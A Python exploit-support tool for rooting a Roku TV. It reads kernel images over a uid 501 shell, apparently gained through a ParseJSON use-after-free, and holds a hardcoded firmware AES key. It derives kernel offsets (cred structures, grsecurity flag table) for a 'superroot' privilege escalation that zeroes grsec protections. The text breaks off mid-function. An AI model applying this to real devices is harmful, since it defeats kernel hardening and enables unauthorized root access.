#!/usr/bin/env python3
"""fallback_kernel.py - coleta/analise do kernel da TV via shell uid=501
(u501sh, fallback do ParseJSON UAF) e de fontes locais (update.roku, dumps
MTD/particao, uImage/vmlinux/ELF), gerando kernels.generated.json +
port-report.json para portar o GhostLock/superroot.

Fluxo na TV (somente leitura; NUNCA escreve/flasha):
  1. app Miragem sem alvo em kernels.json -> ParseJSON UAF -> u501sh (uid501)
     na porta 2223;
  2. no PC:
       python3 tools/fallback_kernel.py --host <ip> --port 2223 \
           --scan-mtd Firmware
     --scan-mtd le SO via uid501/READCHUNK /dev/mtdblock_<Nome> (apenas os
     cabecalhos AImage e a secao do kernel; seguro/tempo controlado).
     --dump-mtd NOME continua disponivel para dump completo da particao
     (com --chunk-size, --max-bytes e progresso); use --analyze-dump para
     analisar o dump depois.
  3. fontes offline (sem TV):
       python3 tools/fallback_kernel.py --update-roku update.roku \
           --target-id ... --model ... --out DIR
       python3 tools/fallback_kernel.py --kernel vmlinux/uImage/dump.bin ...
     update.roku com container AES-128-CBC externo (IV zero, chave publica
     do formato Unixtract) e decriptado em streaming para arquivo temporario;
     depois TAR -> manifest -> AImage -> uImage (CRC32 cabecalho/dados
     validado) -> gzip/lzma -> vmlinux -> kallsyms embutido -> disassembly.

Saidas (sem firmware/dumps no repo):
  OUT/collect.json             coleta uid501 (quando --host)
  OUT/kernels.generated.json   entrada(s) prontas para revisao/PR (schema 1)
  OUT/port-report.json         evidencias, hashes, metodos e TODOs
  OUT/update_roku_analysis.json / kernel_analysis.json (compatibilidade)

Opcoes principais:
  --host/--port               TV com u501sh ativo (porta 2223)
  --out DIR                   diretorio de saida
  --scan-mtd NOME             extrai kernel(s) da particao via uid501 READCHUNK
  --dump-mtd NOME             dump completo read-only da particao (compat)
  --analyze-dump              analisa os dumps gerados por --dump-mtd
  --chunk-size MB             tamanho do READCHUNK/dump (1..8, default 4)
  --max-bytes N               limite de leitura (0 = particao inteira)
  --kernel FILE               analisa kernel/uImage/ELF/dump/update local
  --update-roku FILE          analisa update.roku (decripta/extrai)
  --emit-json [FILE]          grava kernels.generated.json no caminho/OUT
  --target-id/--model/--os-version/--build  metadados do alvo novo
  --no-libs                   nao baixar libBrightScript/libc (compat)
  --keep-temp                 mantem temporarios (debug)

Nao grava kernels.json automaticamente e nao valida offsets na TV: um alvo
novo so entra em kernels.json depois de teste read/root/superroot na TV
(docs/PORTING.md, docs/SUPERROOT.md). Onde a derivacao estatica nao for
segura o campo fica "TODO" explicitamente no JSON/relatorio.
"""
import argparse
import bisect
import collections
import datetime
import gzip
import hashlib
import io
import json
import lzma
import os
import re
import shutil
import socket
import struct
import subprocess
import sys
import tarfile
import tempfile
import time
import zlib

DEFAULT_PORT = 2223
ROKU_UPDATE_AES_KEY = bytes.fromhex("2A54A530E009A3DC03FBC35E23A2C10D")
AIMAGE_TYPES = {
    2: "bloader", 3: "slaveloader", 6: "bootdata", 10: "initfs_cramfs",
    13: "appfs_cramfs", 14: "firmware_blob", 24: "uimage",
    27: "initfs_squashfs", 0x101: "cramfs_auth",
}
APPLY_FLAGS = [
    "chroot_caps", "chroot_deny_mount", "chroot_deny_sysctl",
    "chroot_deny_chmod", "chroot_deny_chroot", "chroot_deny_mknod",
    "chroot_deny_unix", "chroot_deny_shmat", "chroot_enforce_chdir",
    "chroot_restrict_nice", "chroot_deny_bad_rename", "chroot_findtask",
]
LEFT_ENABLED = ["chroot_deny_fchdir", "chroot_deny_pivot", "tpe",
                "tpe_restrict_all", "grsec_lock"]
SYMBOL_MAP = {
    "_stext": ["_stext"],
    "init_cred": ["init_cred"],
    "tcp_wmem_data": ["tcp_wmem", "tcp_wmem_data"],
    "__per_cpu_offset": ["__per_cpu_offset"],
    "runqueues": ["runqueues"],
    "rb_erase": ["rb_erase"],
    "current_chrooted": ["current_chrooted"],
}
_ANALYSIS_CACHE = {}


class U501Error(Exception):
    pass


class U501Client:
    def __init__(self, host, port=DEFAULT_PORT, timeout=8.0):
        self.sock = socket.create_connection((host, int(port)), timeout=timeout)
        self.sock.settimeout(timeout)
        self.buf = bytearray()
        self.banner = self.readline().decode("latin-1", "replace").strip()

    def close(self):
        try:
            self.sock.sendall(b"QUIT\n")
        except Exception:
            pass
        try:
            self.sock.close()
        except Exception:
            pass

    def _fill(self):
        d = self.sock.recv(65536)
        if not d:
            raise U501Error("conexao fechada")
        self.buf += d

    def readline(self):
        while True:
            i = self.buf.find(b"\n")
            if i >= 0:
                line = bytes(self.buf[:i + 1])
                del self.buf[:i + 1]
                return line
            self._fill()

    def readexact(self, n):
        while len(self.buf) < n:
            self._fill()
        out = bytes(self.buf[:n])
        del self.buf[:n]
        return out

    def exec_cmd(self, cmd, max_bytes=8 * 1024 * 1024):
        self.sock.sendall(("EXEC %s\n" % cmd).encode("utf-8", "replace"))
        out = bytearray()
        marker = re.compile(rb"\n__U501SH_RC=(-?\d+)__\n")
        while True:
            self._fill()
            out += self.buf
            self.buf.clear()
            m = marker.search(out)
            if m:
                body = bytes(out[:m.start()])
                rc = int(m.group(1))
                return body.decode("latin-1", "replace"), rc
            if len(out) > max_bytes:
                raise U501Error("EXEC resposta grande demais")

    def stat(self, path):
        self.sock.sendall(("STAT %s\n" % path).encode("utf-8", "replace"))
        line = self.readline().decode("latin-1", "replace").strip()
        return line

    def get(self, path, max_bytes=64 * 1024 * 1024):
        self.sock.sendall(("GET %s\n" % path).encode("utf-8", "replace"))
        line = self.readline().decode("latin-1", "replace").strip()
        if line.startswith("ERR"):
            raise U501Error(line)
        if not line.startswith("DATA "):
            raise U501Error("resposta inesperada: %r" % line[:120])
        n = int(line.split()[1])
        data = self.readexact(n)
        tail = self.readline()
        if tail.strip() != b"END":
            raise U501Error("GET sem END: %r" % tail[:80])
        return data

    def readchunk(self, path, off, n):
        self.sock.sendall(("READCHUNK %s %d %d\n" % (path, off, n)).encode("utf-8", "replace"))
        line = self.readline().decode("latin-1", "replace").strip()
        if line.startswith("ERR"):
            raise U501Error(line)
        if not line.startswith("DATA "):
            raise U501Error("resposta inesperada: %r" % line[:120])
        sz = int(line.split()[1])
        data = self.readexact(sz)
        tail = self.readline()
        if tail.strip() != b"END":
            raise U501Error("READCHUNK sem END")
        return data

    def head(self, path, n=64):
        self.sock.sendall(("HEAD %s %d\n" % (path, n)).encode("utf-8", "replace"))
        line = self.readline().decode("latin-1", "replace").strip()
        if line.startswith("ERR"):
            raise U501Error(line)
        if not line.startswith("DATA "):
            raise U501Error("resposta inesperada: %r" % line[:120])
        sz = int(line.split()[1])
        data = self.readexact(sz)
        tail = self.readline()
        if tail.strip() != b"END":
            raise U501Error("HEAD sem END")
        return data


# ---------------------------------------------------------------------------
# hashes / pequenos utilitarios
# ---------------------------------------------------------------------------
def md5(bs):
    return hashlib.md5(bs).hexdigest()


def sha256(bs):
    return hashlib.sha256(bs).hexdigest()


def hash_file(path, algo="sha256", chunk=1024 * 1024):
    h = hashlib.new(algo)
    with open(path, "rb") as f:
        while True:
            b = f.read(chunk)
            if not b:
                break
            h.update(b)
    return h.hexdigest()


def parse_kallsyms(text):
    syms = {}
    for line in text.splitlines():
        m = re.match(r"^([0-9a-fA-F]+)\s+([A-Za-z])\s+(\S+)$", line.strip())
        if m:
            syms[m.group(3)] = int(m.group(1), 16)
    return syms


def utc_from_ts(ts):
    try:
        return datetime.datetime.fromtimestamp(int(ts), datetime.timezone.utc).isoformat()
    except Exception:
        return None


def hm(obj):
    """Converte recursivamente ints em hex strings para JSON de offsets."""
    if isinstance(obj, dict):
        return {k: hm(v) for k, v in obj.items()}
    if isinstance(obj, list):
        return [hm(v) for v in obj]
    if isinstance(obj, int) and not isinstance(obj, bool):
        return "0x%x" % obj
    return obj


# ---------------------------------------------------------------------------
# kallsyms embutido em kernel ARM Linux 4.9 (base-relative)
# ---------------------------------------------------------------------------
def extract_kallsyms(raw, log=None):
    """Extrai simbolos do kallsyms comprimido dentro de um kernel cru.

    Layout Linux 4.9 ARM (base-relative, labels alinhados a 16 bytes):
      kallsyms_offsets[N] -> kallsyms_relative_base -> kallsyms_num_syms ->
      kallsyms_names (comprimidos por token) -> kallsyms_markers ->
      kallsyms_token_table (256 strings) -> kallsyms_token_index[256] (u16).
    """
    N = len(raw)

    def u32(off):
        return struct.unpack_from("<I", raw, off)[0]

    tok_is_print = lambda c: 32 <= c < 127
    tt = ti = tokens = None
    # procura token_index candidato e token_table imediatamente antes
    for off in range(0, max(0, N - 512), 2):
        if raw[off] != 0 or raw[off + 1] != 0:
            continue
        vals = struct.unpack_from("<256H", raw, off)
        if vals[0] != 0:
            continue
        prev = 0
        ok = True
        for v in vals[1:]:
            if not (prev < v <= prev + 64 and v < 5000):
                ok = False
                break
            prev = v
        if not ok:
            continue
        for cand_end in range(off, max(off - 16, -1), -1):
            if cand_end <= 0 or raw[cand_end - 1] != 0:
                continue
            j = cand_end - 1
            k = j - 1
            while k >= 0 and tok_is_print(raw[k]):
                k -= 1
            if k >= 0 and raw[k] != 0:
                continue
            tokstart = k + 1
            start = tokstart - vals[255]
            if start < 0 or start > off:
                continue
            if not all(0 <= start + v < off and 32 <= raw[start + v] < 127 for v in vals):
                continue
            end = start + vals[255]
            while end < len(raw) and raw[end] != 0:
                end += 1
            if end + 1 == cand_end:
                tt, ti = start, off
                tokens = [raw[start + v:raw.find(b"\0", start + v)] for v in vals]
                break
        if tt is not None:
            break
    if tt is None:
        raise ValueError("kallsyms_token_table/index nao encontrado")

    markers = mstart = mend = None
    for pad in range(0, 16, 4):
        end = tt - pad
        if end < 4 or end % 4:
            continue
        idx = end - 4
        if u32(idx) == 0:
            continue
        cur = idx
        vals = [u32(cur)]
        while cur - 4 >= 0 and u32(cur - 4) < u32(cur):
            cur -= 4
            vals.append(u32(cur))
        vals = vals[::-1]
        if len(vals) >= 2 and vals[0] == 0 and all(vals[i] < vals[i + 1] for i in range(len(vals) - 1)):
            mstart, mend, markers = cur, end, vals
            break
    if markers is None:
        raise ValueError("kallsyms_markers nao encontrado")
    M = len(markers)
    lo = (M - 1) * 256 + 1
    hi = M * 256
    found = None
    start_scan = ((mstart - 4) // 16) * 16
    for ns_off in range(start_scan, max(-1, mstart - 8 * 1024 * 1024), -16):
        num = u32(ns_off)
        if not (lo <= num <= hi):
            continue
        names_start = (ns_off + 4 + 15) & ~15
        ok = True
        off = 0
        for i in range(num):
            if names_start + off >= mstart or (i & 0xff) == 0 and markers[i >> 8] != off:
                ok = False
                break
            ln = raw[names_start + off]
            off += 1
            if ln == 0 or ln > 127 or names_start + off + ln > mstart:
                ok = False
                break
            try:
                if i < 8 or i == num - 1:
                    s = "".join(tokens[b].decode("latin-1") for b in raw[names_start + off:names_start + off + ln])
                    if len(s) < 2 or not (s[0].isalnum() or s[0] == "?"):
                        ok = False
                        break
            except Exception:
                ok = False
                break
            off += ln
        if not ok:
            continue
        names = []
        off = 0
        ok = True
        for i in range(num):
            if (i & 0xff) == 0 and markers[i >> 8] != off:
                ok = False
                break
            ln = raw[names_start + off]
            off += 1
            s = "".join(tokens[b].decode("latin-1") for b in raw[names_start + off:names_start + off + ln])
            off += ln
            if not s or not (s[0].isalnum() or s[0] == "?"):
                ok = False
                break
            names.append(s)
        if not ok:
            continue
        if not (0 <= mstart - (names_start + off) <= 15):
            continue
        found = (ns_off, names_start, num, names, off)
        break
    if not found:
        raise ValueError("kallsyms_num_syms/kallsyms_names nao encontrado")
    ns_off, names_start, num, names, names_len = found

    rb = rb_off = None
    for cand in range(ns_off - 16, ns_off, 4):
        v = u32(cand)
        if 0x80000000 <= v < 0x90000000:
            rb, rb_off = v, cand
            break
    if rb is None:
        raise ValueError("kallsyms_relative_base nao encontrado")
    arr_align = (num * 4 + 15) & ~15
    arr_off = rb_off - arr_align
    if arr_off < 0:
        raise ValueError("kallsyms_offsets fora da imagem")
    addrs = []
    for i in range(num):
        o = u32(arr_off + 4 * i)
        if o & 0x80000000:
            a = (rb - 1 - o) & 0xffffffff
        else:
            a = (rb + o) & 0xffffffff
        addrs.append(a)
    if not all(addrs[i] <= addrs[i + 1] for i in range(len(addrs) - 1)):
        raise ValueError("kallsyms_offsets nao ordenados")
    syms = {}
    sym_types = {}
    for nm, addr in zip(names, addrs):
        name = nm[1:]
        typ = nm[0]
        if name not in syms:
            syms[name] = addr
            sym_types[name] = typ
    meta = {
        "token_table_off": hex(tt), "token_index_off": hex(ti),
        "markers_off": hex(mstart), "markers_count": M,
        "num_syms_off": hex(ns_off), "num_syms": num,
        "names_off": hex(names_start), "relative_base_off": hex(rb_off),
        "relative_base": hex(rb), "offsets_off": hex(arr_off),
    }
    return {"symbols": syms, "types": sym_types, "meta": meta, "relative_base": rb}


# ---------------------------------------------------------------------------
# ELF32 little-endian ARM minimo (para --kernel vmlinux.elf)
# ---------------------------------------------------------------------------
def load_elf32(data):
    if data[:4] != b"\x7fELF" or data[4] != 1 or data[5] != 1:
        raise ValueError("ELF nao e 32-bit little-endian")
    e_phoff, e_shoff = struct.unpack_from("<II", data, 28)
    e_ehsize, e_phentsize, e_phnum, e_shentsize, e_shnum, e_shstrndx = struct.unpack_from("<HHHHHH", data, 40)
    # PT_LOAD
    segs = []
    for i in range(e_phnum):
        o = e_phoff + i * e_phentsize
        if o + 32 > len(data):
            break
        p_type, p_offset, p_vaddr, p_paddr, p_filesz, p_memsz, p_flags, p_align = struct.unpack_from("<8I", data, o)
        if p_type == 1 and p_filesz > 0:
            segs.append((p_vaddr, p_offset, p_filesz))
    shdrs = []
    for i in range(e_shnum):
        o = e_shoff + i * e_shentsize
        if o + 40 > len(data):
            break
        name, typ, flags, addr, off, size, link, info, align, entsize = struct.unpack_from("<10I", data, o)
        shdrs.append({"name": name, "type": typ, "flags": flags, "addr": addr, "offset": off,
                      "size": size, "link": link, "entsize": entsize})
    if not segs:
        for sh in shdrs:
            if (sh["flags"] & 2) and sh["type"] == 1 and sh["size"] > 0 and sh["addr"]:
                segs.append((sh["addr"], sh["offset"], sh["size"]))
    if not segs:
        raise ValueError("ELF sem segmentos carregaveis")
    base = min(v for v, _, _ in segs)
    end = max(v + sz for v, _, sz in segs)
    image = bytearray(end - base)
    for v, off, sz in segs:
        chunk = data[off:off + sz]
        image[v - base:v - base + len(chunk)] = chunk
    syms = {}
    sym_types = {}
    funcs = []
    # symtab
    for sh in shdrs:
        if sh["type"] != 2:
            continue
        strtab = shdrs[sh["link"]] if sh["link"] < len(shdrs) else None
        if not strtab:
            continue
        st = data[strtab["offset"]:strtab["offset"] + strtab["size"]]
        for i in range(sh["size"] // 16):
            o = sh["offset"] + i * 16
            if o + 16 > len(data):
                break
            st_name, st_value, st_size, st_info, st_other, st_shndx = struct.unpack_from("<IIIBBH", data, o)
            if st_name == 0 or st_name >= len(st):
                continue
            e = st.find(b"\0", st_name)
            if e < 0:
                continue
            name = st[st_name:e].decode("latin-1", "replace")
            typ = st_info & 0xf
            if st_value:
                syms[name] = st_value
                sym_types[name] = typ
                if typ in (2, 10):
                    funcs.append((st_value, name))
    if not funcs:
        funcs = [(v, k) for k, v in syms.items() if base <= v < end]
    funcs.sort()
    return bytes(image), base, syms, sym_types, funcs


# ---------------------------------------------------------------------------
# analise estatica de offsets (disassembly Thumb-2 + ctl_table + literais)
# ---------------------------------------------------------------------------
class KernelAnalyzer:
    def __init__(self, raw, base, syms, sym_types=None, funcs=None, log=print):
        self.raw = raw
        self.base = base
        self.syms = dict(syms)
        self.sym_types = sym_types or {}
        self.log = log
        if funcs is None:
            funcs = [(v, k) for k, v in self.syms.items() if self.sym_types.get(k, 2) in (2, 10, 0)]
        # remove enderecos duplicados mantendo nomes; ordena
        funcs = sorted(funcs)
        self.funcs = funcs
        self.addrs = [a for a, _ in funcs]
        try:
            from capstone import Cs, CS_ARCH_ARM, CS_MODE_THUMB
            self._Cap = (Cs, CS_ARCH_ARM, CS_MODE_THUMB)
        except Exception as e:
            self._Cap = None
            self.cap_error = str(e)
        self.md = None
        if self._Cap:
            Cs, arch, mode = self._Cap
            self.md = Cs(arch, mode)
            self.md.detail = True

    def u32(self, off):
        return struct.unpack_from("<I", self.raw, off)[0]

    def va_off(self, va):
        return va - self.base

    def cstr(self, va):
        o = self.va_off(va)
        if o < 0 or o >= len(self.raw):
            return None
        e = self.raw.find(b"\0", o)
        return self.raw[o:e].decode("latin-1", "replace")

    def find_str(self, s):
        o = self.raw.find(s + b"\0")
        return self.base + o if o >= 0 else None

    def ptr_hits(self, va):
        pat = struct.pack("<I", va)
        out = []
        i = 0
        while True:
            i = self.raw.find(pat, i)
            if i < 0:
                break
            out.append(i)
            i += 1
        return out

    def func_range(self, name, limit=0x400):
        if name not in self.syms:
            return None
        va = self.syms[name]
        i = bisect.bisect_right(self.addrs, va)
        nxt = self.funcs[i][0] if i < len(self.funcs) else va + limit
        if nxt <= va:
            nxt = va + limit
        return va, min(nxt, va + limit)

    def disasm(self, name, limit=0x400):
        if not self.md or name not in self.syms:
            return []
        fr = self.func_range(name, limit)
        if not fr:
            return []
        va, end = fr
        o = self.va_off(va)
        if o < 0:
            return []
        return list(self.md.disasm(self.raw[o:o + max(0, end - va)], va))

    def lit(self, ins):
        from capstone.arm import ARM_OP_MEM, ARM_REG_PC
        for op in ins.operands:
            if op.type == ARM_OP_MEM and op.mem.base == ARM_REG_PC:
                ea = ((ins.address + 4) & ~3) + op.mem.disp
                if 0 <= self.va_off(ea) <= len(self.raw) - 4:
                    return self.u32(self.va_off(ea))
        return None

    def mem(self, ins):
        from capstone.arm import ARM_OP_MEM, ARM_REG_INVALID
        for op in ins.operands:
            if op.type == ARM_OP_MEM and op.mem.base != ARM_REG_INVALID:
                return ins.reg_name(op.mem.base), op.mem.disp
        return None

    def branch_targets(self, ins):
        from capstone.arm import ARM_OP_IMM
        for op in ins.operands:
            if op.type == ARM_OP_IMM:
                return op.imm & 0xffffffff
        return None

    def analyze(self):
        offsets = {}
        evidence = {}
        todos = []
        superroot = None
        details = {}
        if not self.md:
            return {"offsets": {k: "TODO" for k in [
                "_stext", "init_cred", "tcp_wmem_data", "__per_cpu_offset",
                "runqueues", "rb_erase", "current_chrooted", "rq_curr",
                "rq_idle", "task_fs", "task_nsproxy", "task_real_cred",
                "task_cred", "fs_root", "mnt_namespace_root", "page_offset",
                "task_size", "thread_size", "ghost_buf", "init_task",
                "init_fs", "init_nsproxy", "panic_on_oops"]},
                "superroot": {"method": "ghostlock-u32-write", "grsec_block": "TODO",
                              "grsec_lock": "TODO", "flags": {}, "apply": APPLY_FLAGS},
                "evidence": evidence, "todos": [{"field": "*", "why": "capstone ausente: " + self.cap_error}],
                "details": details}

        def mark_todo(field, e, method=""):
            offsets[field] = "TODO"
            todos.append({"field": field, "method": method,
                          "why": "derivacao estatica falhou: %s" % e})
            self.log("[warn] %s: %s" % (field, e))

        # simbolos de funcao basicos
        for key in ("_stext", "rb_erase", "current_chrooted"):
            if key in self.syms:
                offsets[key] = self.syms[key]
                evidence[key] = "simbolo de funcao '%s' no kallsyms/ELF: 0x%x" % (key, self.syms[key])
            else:
                mark_todo(key, "simbolo ausente no kallsyms", "simbolo")

        # tcp_wmem ctl_table
        try:
            tcp_va = self.find_str(b"tcp_wmem")
            if not tcp_va:
                raise ValueError("string tcp_wmem ausente")
            tcp_entry = None
            for h in self.ptr_hits(tcp_va):
                maxlen = self.u32(h + 8)
                mode = struct.unpack_from("<H", self.raw, h + 12)[0]
                handler = self.u32(h + 20)
                if maxlen == 12 and mode == 0o644 and (handler & ~1) in (
                        self.syms.get("proc_dointvec"), self.syms.get("proc_dointvec_minmax")):
                    tcp_entry = h
                    break
            if tcp_entry is None:
                raise ValueError("entrada ctl_table tcp_wmem nao encontrada")
            offsets["tcp_wmem_data"] = self.base + tcp_entry + 4
            evidence["tcp_wmem_data"] = (
                "ctl_table 'tcp_wmem' @0x%x (maxlen=12, mode=0644, handler=0x%x); "
                "campo data (+4) @0x%x" % (self.base + tcp_entry,
                                           self.u32(tcp_entry + 20),
                                           self.base + tcp_entry + 4))
        except Exception as e:
            mark_todo("tcp_wmem_data", e, "ctl_table via string tcp_wmem + validacao maxlen/mode/handler")

        # superroot: tabela ctl_table 'grsecurity' -> filho com handler proc_dointvec_secure
        try:
            gr_va = self.find_str(b"grsecurity")
            child = None
            gr_entry = None
            for h in self.ptr_hits(gr_va or 0):
                if self.u32(h) == gr_va and self.u32(h + 4) == 0 and self.u32(h + 8) == 0:
                    ch = self.u32(h + 16)
                    if self.base <= ch < self.base + len(self.raw):
                        child, gr_entry = ch, h
                        break
            if child is None:
                raise ValueError("entrada ctl_table 'grsecurity' com child nao encontrada")
            secure = self.syms.get("proc_dointvec_secure")
            entries = []
            off = self.va_off(child)
            for i in range(64):
                e = off + i * 0x24
                pn = self.u32(e)
                data = self.u32(e + 4)
                maxlen = self.u32(e + 8)
                mode = struct.unpack_from("<H", self.raw, e + 12)[0]
                handler = self.u32(e + 20)
                if pn == 0 and data == 0 and maxlen == 0 and mode == 0 and handler == 0:
                    break
                entries.append({"name": self.cstr(pn) if pn else None, "data": data,
                                "maxlen": maxlen, "mode": mode, "handler": handler,
                                "entry": self.base + e})
            sec = [e for e in entries if e["name"] and secure and (e["handler"] & ~1) == secure]
            if not sec:
                raise ValueError("nenhuma entrada grsec com proc_dointvec_secure")
            grsec_block = min(e["data"] for e in sec)
            flag_entries = [e for e in entries if e["name"] and (
                (secure and (e["handler"] & ~1) == secure) or e["name"] == "romount_protect")]
            flags = {e["name"]: e["data"] - grsec_block for e in flag_entries}
            grsec_lock = next((e["data"] for e in entries if e["name"] == "grsec_lock"), None)
            if grsec_lock is None:
                raise ValueError("grsec_lock ausente na tabela")
            superroot = {
                "method": "ghostlock-u32-write",
                "grsec_block": grsec_block,
                "grsec_lock": grsec_lock,
                "apply": list(APPLY_FLAGS),
                "flags": flags,
                "left_enabled": list(LEFT_ENABLED),
                "verified": [],
                "lock_optional": False,
                "note": ("derivado estaticamente da ctl_table grsecurity @0x%x (child @0x%x, "
                         "handler proc_dointvec_secure); NAO validado na TV; escrever 0 (u32) em "
                         "grsec_block+offset, uma flag por corrida (docs/SUPERROOT.md)" % (
                             self.base + gr_entry, child)),
            }
            evidence["superroot"] = {
                "grsecurity_entry": "0x%x" % (self.base + gr_entry),
                "ctl_table_child": "0x%x" % child,
                "entries_count": len(entries),
                "entries": [{"name": e["name"], "data": "0x%x" % e["data"],
                             "offset_from_block": "0x%x" % (e["data"] - grsec_block),
                             "handler": "0x%x" % e["handler"], "mode": oct(e["mode"])}
                            for e in entries if e["name"]],
            }
            details["grsec_entries"] = entries
        except Exception as e:
            superroot = {"method": "ghostlock-u32-write", "grsec_block": "TODO", "grsec_lock": "TODO",
                         "apply": list(APPLY_FLAGS), "flags": {}, "left_enabled": list(LEFT_ENABLED),
                         "verified": [], "lock_optional": False,
                         "note": "TODO: ctl_table grsecurity nao derivada automaticamente"}
            mark_todo("superroot", e, "ctl_table grsecurity + proc_dointvec_secure")

        # init_cred
        try:
            if "init_cred" in self.syms and self._looks_like_cred(self.syms["init_cred"]):
                ic = self.syms["init_cred"]
                evidence["init_cred"] = "simbolo init_cred no ELF: 0x%x (validado struct cred)" % ic
                offsets["init_cred"] = ic
            else:
                cands = {}
                for ins in self.disasm("prepare_kernel_cred", 0x220):
                    l = self.lit(ins)
                    if l and 0x80000000 <= l < 0x81000000 and self._looks_like_cred(l):
                        cands[l] = ins.address
                if len(cands) != 1:
                    raise ValueError("candidatos init_cred=%s" % [hex(x) for x in cands])
                ic, src = next(iter(cands.items()))
                offsets["init_cred"] = ic
                evidence["init_cred"] = (
                    "literal de prepare_kernel_cred @0x%x (branch daemon==NULL) aponta 0x%x; "
                    "validado struct cred (usage>0, uids/gids=0, caps completas)" % (src, ic))
        except Exception as e:
            mark_todo("init_cred", e, "literal de prepare_kernel_cred + validacao struct cred")

        # init_idle -> __per_cpu_offset, runqueues, rq_curr/rq_idle
        runq_reg = None
        try:
            insns = self.disasm("init_idle", 0x180)
            percpu = runq = None
            idx_ins = None
            for idx, ins in enumerate(insns):
                if ins.mnemonic.startswith("ldr"):
                    lit = self.lit(ins)
                    if lit and 0x80000000 <= lit < 0x81000000:
                        dest = ins.reg_name(ins.operands[0].reg) if ins.operands and ins.operands[0].type == 1 else None
                        for j in range(idx + 1, min(idx + 16, len(insns))):
                            in2 = insns[j]
                            if in2.mnemonic.startswith("ldr"):
                                for op in in2.operands:
                                    if op.type == 3 and op.mem.base != 0 and op.mem.index != 0:
                                        if in2.reg_name(op.mem.base) == dest:
                                            percpu, idx_ins = lit, j
                                            break
                            if percpu:
                                break
                    if percpu:
                        break
            if percpu is None or idx_ins is None:
                raise ValueError("literal __per_cpu_offset/ldr indexado ausente em init_idle")
            iddest = insns[idx_ins].reg_name(insns[idx_ins].operands[0].reg)
            for k in range(idx_ins + 1, min(idx_ins + 20, len(insns))):
                ins = insns[k]
                if ins.mnemonic.startswith("ldr"):
                    lit = self.lit(ins)
                    if lit and 0x80000000 <= lit < 0x81000000:
                        dest = ins.reg_name(ins.operands[0].reg) if ins.operands and ins.operands[0].type == 1 else None
                        for j in range(k + 1, min(k + 10, len(insns))):
                            in2 = insns[j]
                            if in2.mnemonic.startswith("add"):
                                regs_ = [in2.reg_name(op.reg) for op in in2.operands if op.type == 1]
                                if regs_ and regs_[0] == dest and iddest in regs_[1:]:
                                    runq, runq_reg = lit, dest
                                    break
                    if runq:
                        break
            if percpu is None or runq is None:
                raise ValueError("literais __per_cpu_offset/runqueues nao identificados")
            offsets["__per_cpu_offset"] = percpu
            offsets["runqueues"] = runq
            evidence["__per_cpu_offset"] = (
                "literal @0x%x lido em init_idle e usado como base de __per_cpu_offset[cpu] "
                "(ldr [base, cpu, lsl #2])" % insns[0].address if False else
                "literal em init_idle (ldr indexado lsl #2) = 0x%x" % percpu)
            evidence["runqueues"] = (
                "literal em init_idle somado a __per_cpu_offset[cpu] (per-cpu runqueues) = 0x%x" % runq)
            # rq stores no mesmo register
            st = []
            for ins in insns:
                if ins.mnemonic.startswith("str"):
                    m = self.mem(ins)
                    if m and m[0] == runq_reg:
                        src = ins.reg_name(ins.operands[0].reg) if ins.operands[0].type == 1 else None
                        st.append((m[1], src))
            pairs = []
            for i, (o1, s1) in enumerate(st):
                for o2, s2 in st[i + 1:]:
                    if s1 == s2 and o1 != o2 and abs(o1 - o2) == 4 and 0x200 < min(o1, o2) < 0x800:
                        pairs.append(tuple(sorted((o1, o2))))
            if not pairs:
                raise ValueError("stores rq->curr/idle nao encontrados em init_idle: %s" % st)
            c, idl = pairs[0]
            offsets["rq_curr"], offsets["rq_idle"] = c, idl
            evidence["rq_curr"] = "init_idle: store do task idle em rq+0x%x (campo curr de struct rq)" % c
            evidence["rq_idle"] = "init_idle: store do task idle em rq+0x%x (campo idle, vizinho +4)" % idl
        except Exception as e:
            mark_todo("__per_cpu_offset", e, "literal + ldr indexado em init_idle")
            mark_todo("runqueues", e, "literal somado a per_cpu_offset em init_idle")
            mark_todo("rq_curr", e, "store em init_idle")
            mark_todo("rq_idle", e, "store em init_idle")

        task_fs = task_ns = None
        # task_real_cred / task_cred via commit_creds
        try:
            insns = self.disasm("commit_creds", 0x260)
            cti = self.syms.get("current_thread_info")
            taskreg = None
            for idx, ins in enumerate(insns):
                if ins.mnemonic.startswith("bl") and self.branch_targets(ins) == cti:
                    for j in range(idx + 1, min(idx + 10, len(insns))):
                        in2 = insns[j]
                        if in2.mnemonic.startswith("ldr"):
                            for op in in2.operands:
                                if op.type == 3 and op.mem.disp == 0xc:
                                    taskreg = in2.reg_name(in2.operands[0].reg)
                                    break
                        if taskreg:
                            break
                if taskreg:
                    break
            if not taskreg:
                raise ValueError("taskreg (current_thread_info()->task +0xc) nao encontrado")
            stores = {}
            for ins in insns:
                if ins.mnemonic.startswith("str"):
                    m = self.mem(ins)
                    if m and m[0] == taskreg:
                        src = ins.reg_name(ins.operands[0].reg) if ins.operands[0].type == 1 else None
                        stores.setdefault(src, []).append(m[1])
            credpair = None
            for src, offs in stores.items():
                if len(offs) == 2 and abs(offs[0] - offs[1]) > 4 and 0x200 < min(offs) and max(offs) < 0x900:
                    credpair = tuple(sorted(offs))
                    break
            if not credpair:
                raise ValueError("pares de store de cred nao encontrados: %s" % stores)
            offsets["task_real_cred"], offsets["task_cred"] = credpair
            evidence["task_real_cred"] = (
                "commit_creds: store do novo cred em task+0x%x (real_cred; menor offset)" % credpair[0])
            evidence["task_cred"] = (
                "commit_creds: store do novo cred em task+0x%x (cred; maior offset)" % credpair[1])
        except Exception as e:
            mark_todo("task_real_cred", e, "stores de cred em commit_creds")
            mark_todo("task_cred", e, "stores de cred em commit_creds")

        def task_alias_offset(fname):
            insns = self.disasm(fname, 0x1a0)
            aliases = {"r0"}
            for ins in insns[:12]:
                if ins.mnemonic.startswith("mov") and len(ins.operands) == 2 and ins.operands[1].type == 1:
                    src = ins.reg_name(ins.operands[1].reg)
                    dst = ins.reg_name(ins.operands[0].reg)
                    if src in aliases:
                        aliases.add(dst)
            loads = set()
            stores = set()
            for ins in insns:
                m = self.mem(ins)
                if m and m[0] in aliases and 0x200 < m[1] < 0x900:
                    if ins.mnemonic.startswith("ldr"):
                        loads.add(m[1])
                    if ins.mnemonic.startswith("str"):
                        stores.add(m[1])
            return loads & stores

        try:
            cand = task_alias_offset("exit_fs")
            if len(cand) != 1:
                raise ValueError("candidatos task_fs=%s" % sorted(cand))
            task_fs = cand.pop()
            offsets["task_fs"] = task_fs
            evidence["task_fs"] = "exit_fs: ldr/str do ponteiro fs em task+0x%x" % task_fs
        except Exception as e:
            mark_todo("task_fs", e, "load/store em exit_fs")

        try:
            cand = task_alias_offset("switch_task_namespaces")
            if len(cand) != 1:
